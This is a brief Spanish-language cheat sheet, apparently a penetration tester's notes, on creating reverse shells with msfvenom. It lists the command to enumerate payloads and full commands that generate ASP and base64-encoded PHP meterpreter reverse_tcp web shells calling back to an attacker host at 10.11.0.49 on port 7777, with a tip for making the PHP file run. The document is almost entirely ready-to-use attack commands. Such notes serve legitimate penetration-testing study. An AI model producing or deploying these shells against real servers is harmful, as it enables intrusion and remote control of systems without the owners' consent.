# Creación de shells con msfvenom
* Listar payloads

`msfvenom -l payloads`
* Shell en ASP

`msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.11.0.49 LPORT=7777 -f asp > shell.asp`
* Shell en PHP (**IMPORTANTE**: Añadir en el archivo resultante `<?php` y `?>`)

`msfvenom -p php/meterpreter/reverse_tcp LHOST=10.11.0.49 LPORT=7777-e php/base64 -f raw > shell.php`